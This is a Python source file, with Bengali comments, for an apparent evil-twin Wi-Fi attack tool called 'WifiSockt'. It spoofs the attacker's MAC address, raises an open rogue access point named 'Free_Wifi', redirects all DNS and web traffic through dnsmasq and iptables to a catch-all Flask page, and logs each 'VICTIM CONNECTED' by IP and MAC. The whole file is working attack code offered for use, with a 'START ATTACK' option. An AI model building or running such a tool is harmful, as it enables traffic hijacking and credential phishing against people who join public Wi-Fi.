import os
import sys
import subprocess
import time
import signal
import threading
import re
from flask import Flask, render_template, send_from_directory
import logging

# --- কালার এবং স্টাইল ---
R = "\033[91m"  # Red
G = "\033[92m"  # Green
C = "\033[96m"  # Cyan
Y = "\033[93m"  # Yellow
P = "\033[95m"  # Purple
W = "\033[0m"   # Reset
BOLD = "\033[1m"

# --- গ্লোবাল ভেরিয়েবল ---
INTERFACE = "wlan0"
GATEWAY = "10.0.0.1"
SSID = "Free_Wifi"
CURRENT_MAC = "Original"
LEASE_FILE = "/tmp/dnsmasq.leases"

# --- ফ্লাস্ক সেটআপ ---
app = Flask(__name__)
log = logging.getLogger('werkzeug')
log.setLevel(logging.ERROR)
cli = sys.modules['flask.cli']
cli.show_server_banner = lambda *x: None

@app.route('/static/<path:filename>')
def serve_static(filename):
    return send_from_directory('static', filename)

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def catch_all(path):
    return render_template('index.html')

# --- হেল্পার ফাংশন ---

def run_command(cmd):
    subprocess.call(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def clear():
    os.system('clear')

def get_current_mac(iface):
    try:
        output = subprocess.check_output(f"ifconfig {iface}", shell=True).decode()
        mac = re.search(r"ether\s+([0-9a-fA-F:]{17})", output)
        if mac:
            return mac.group(1)
        return "Unknown"
    except:
        return "Unknown"

def banner():
    clear()
    print(P + """
    ██╗    ██╗██╗███████╗██╗███████╗ ██████╗  ██████╗██╗  ██╗████████╗
    ██║    ██║██║██╔════╝██║██╔════╝██╔═══██╗██╔════╝██║ ██╔╝╚══██╔══╝
    ██║ █╗ ██║██║█████╗  ██║███████╗██║   ██║██║     █████╔╝    ██║   
    ██║███╗██║██║██╔══╝  ██║╚════██║██║   ██║██║     ██╔═██╗    ██║   
    ╚███╔███╔╝██║██║     ██║███████║╚██████╔╝╚██████╗██║  ██╗   ██║   
     ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝╚══════╝ ╚═════╝  ╚═════╝╚═╝  ╚═╝   ╚═╝   
    """ + W)
    print(f"    {R}[+] Version: 5.0 (MAC Spoofing Edition){W}")
    print(f"    {G}[+] Developer: NexloCode{W}")
    print("    --------------------------------------------------------")

def check_dependencies():
    tools = ["hostapd", "dnsmasq", "macchanger", "airmon-ng"]
    missing = []
    for tool in tools:
        if subprocess.call(f"which {tool}", shell=True, stdout=subprocess.DEVNULL) != 0:
            missing.append(tool)
    
    if missing:
        print(R + f"[!] Missing Tools: {', '.join(missing)}")
        print(Y + "[*] Installing... (Requires Internet)")
        run_command("apt-get update && apt-get install -y hostapd dnsmasq macchanger aircrack-ng")
        print(G + "[✔] Installation Complete!" + W)
        time.sleep(2)

# --- ফিচার ফাংশন ---

def change_mac_address():
    """ ম্যাক অ্যাড্রেস পরিবর্তন করার ফাংশন """
    global CURRENT_MAC
    banner()
    print(C + f"[?] Current Interface: {INTERFACE}")
    print(f"[?] Current MAC: {get_current_mac(INTERFACE)}" + W)
    print("\n1. Random MAC (Recommended)")
    print("2. Custom MAC (e.g., 00:11:22:33:44:55)")
    print("3. Reset to Original")
    print("4. Back to Menu")
    
    choice = input(f"\n{R}>>{W} Select Option: ")
    
    print(Y + "[*] Applying Changes..." + W)
    run_command(f"ifconfig {INTERFACE} down")
    
    if choice == '1':
        run_command(f"macchanger -r {INTERFACE}")
        CURRENT_MAC = "Randomized"
    elif choice == '2':
        new_mac = input("Enter MAC Address: ")
        run_command(f"macchanger -m {new_mac} {INTERFACE}")
        CURRENT_MAC = f"Custom ({new_mac})"
    elif choice == '3':
        run_command(f"macchanger -p {INTERFACE}")
        CURRENT_MAC = "Original"
    
    run_command(f"ifconfig {INTERFACE} up")
    print(G + f"[✔] MAC Address Updated: {get_current_mac(INTERFACE)}" + W)
    time.sleep(2)

def settings_menu():
    """ মেইন কনফিগারেশন মেনু """
    global SSID, INTERFACE
    while True:
        banner()
        print(f"{BOLD}CURRENT SETTINGS:{W}")
        print(f"[{C}1{W}] Interface   : {G}{INTERFACE}{W}")
        print(f"[{C}2{W}] Wi-Fi Name  : {G}{SSID}{W}")
        print(f"[{C}3{W}] MAC Address : {Y}{CURRENT_MAC}{W} [{get_current_mac(INTERFACE)}]")
        print("-" * 40)
        print(f"[{G}4{W}] {R}START ATTACK{W} (Run Tool)")
        print(f"[{R}0{W}] Exit")
        
        opt = input(f"\n{C}WifiSockt > {W}")
        
        if opt == '1':
            print("\nAvailable Interfaces:")
            ifaces = [i for i in os.listdir('/sys/class/net') if i.startswith('w')]
            for idx, i in enumerate(ifaces):
                print(f"{idx+1}. {i}")
            try:
                sel = int(input("Select Number: ")) - 1
                INTERFACE = ifaces[sel]
            except:
                pass
        elif opt == '2':
            SSID = input("\nEnter New SSID: ")
        elif opt == '3':
            change_mac_address()
        elif opt == '4':
            break
        elif opt == '0':
            sys.exit()

def setup_attack():
    banner()
    print(Y + "[*] Cleaning Processes..." + W)
    run_command("airmon-ng check kill")
    run_command("service NetworkManager stop")
    run_command("killall dnsmasq hostapd")
    
    # ম্যাক চেঞ্জ করার পর ইন্টারফেস আবার কনফিগ করা
    run_command(f"ifconfig {INTERFACE} down")
    run_command(f"ifconfig {INTERFACE} {GATEWAY} netmask 255.255.255.0 up")

    print(Y + "[*] Generating Config Files..." + W)
    # Hostapd
    with open("hostapd.conf", "w") as f:
        f.write(f"interface={INTERFACE}\nssid={SSID}\nhw_mode=g\nchannel=6\nauth_algs=1\nwmm_enabled=0\n")

    # Dnsmasq
    with open("dnsmasq.conf", "w") as f:
        f.write(f"interface={INTERFACE}\ndhcp-range=10.0.0.10,10.0.0.100,12h\ndhcp-option=3,{GATEWAY}\ndhcp-option=6,{GATEWAY}\naddress=/#/{GATEWAY}\ndhcp-leasefile={LEASE_FILE}\n")

    print(Y + "[*] Starting Services..." + W)
    subprocess.Popen(["hostapd", "hostapd.conf"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    subprocess.Popen(["dnsmasq", "-C", "dnsmasq.conf", "-d"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    run_command(f"iptables -t nat -A PREROUTING -i {INTERFACE} -p tcp --dport 80 -j DNAT --to-destination {GATEWAY}:80")
    run_command(f"iptables -t nat -A PREROUTING -i {INTERFACE} -p udp --dport 53 -j DNAT --to-destination {GATEWAY}:53")
    run_command("iptables -t nat -A POSTROUTING -j MASQUERADE")

def monitor_victims():
    print(G + f"\n[*] Waiting for connections on '{SSID}'...\n" + W)
    seen = []
    while True:
        if os.path.exists(LEASE_FILE):
            with open(LEASE_FILE, 'r') as f:
                for line in f:
                    parts = line.split()
                    if len(parts) >= 3:
                        mac = parts[1]
                        ip = parts[2]
                        device = parts[3] if len(parts) > 3 else "Unknown"
                        if mac not in seen:
                            seen.append(mac)
                            print(f"{R}[!] VICTIM CONNECTED:{W} {C}{ip}{W} | {Y}{mac}{W} | {device}")
        time.sleep(2)

def cleanup(signal, frame):
    print(f"\n\n{R}[!] Restore & Exit...{W}")
    run_command("killall dnsmasq hostapd")
    run_command("iptables -F")
    run_command("iptables -t nat -F")
    run_command("service NetworkManager start")
    # ম্যাক এড্রেস রিসেট করা (অপশনাল, সেফটির জন্য)
    run_command(f"macchanger -p {INTERFACE}")
    if os.path.exists(LEASE_FILE):
        os.remove(LEASE_FILE)
    print(f"{G}[✔] Done.{W}")
    sys.exit(0)

# --- মেইন ---
if __name__ == "__main__":
    if os.geteuid() != 0:
        sys.exit("Run as root!")
    
    signal.signal(signal.SIGINT, cleanup)
    check_dependencies()
    
    # মেনু রান করা
    settings_menu()
    
    # অ্যাটাক শুরু
    setup_attack()
    
    # মনিটরিং থ্রেড
    t = threading.Thread(target=monitor_victims)
    t.daemon = True
    t.start()
    
    print(f"{R}----------------------------------------{W}")
    print(f"{BOLD}[☢] STATUS: RUNNING{W}")
    print(f"{BOLD}[☢] MAC:    {get_current_mac(INTERFACE)}{W}")
    print(f"{R}----------------------------------------{W}")

    try:
        app.run(host='0.0.0.0', port=80, debug=False)
    except Exception as e:
        print(e)
        cleanup(None, None)
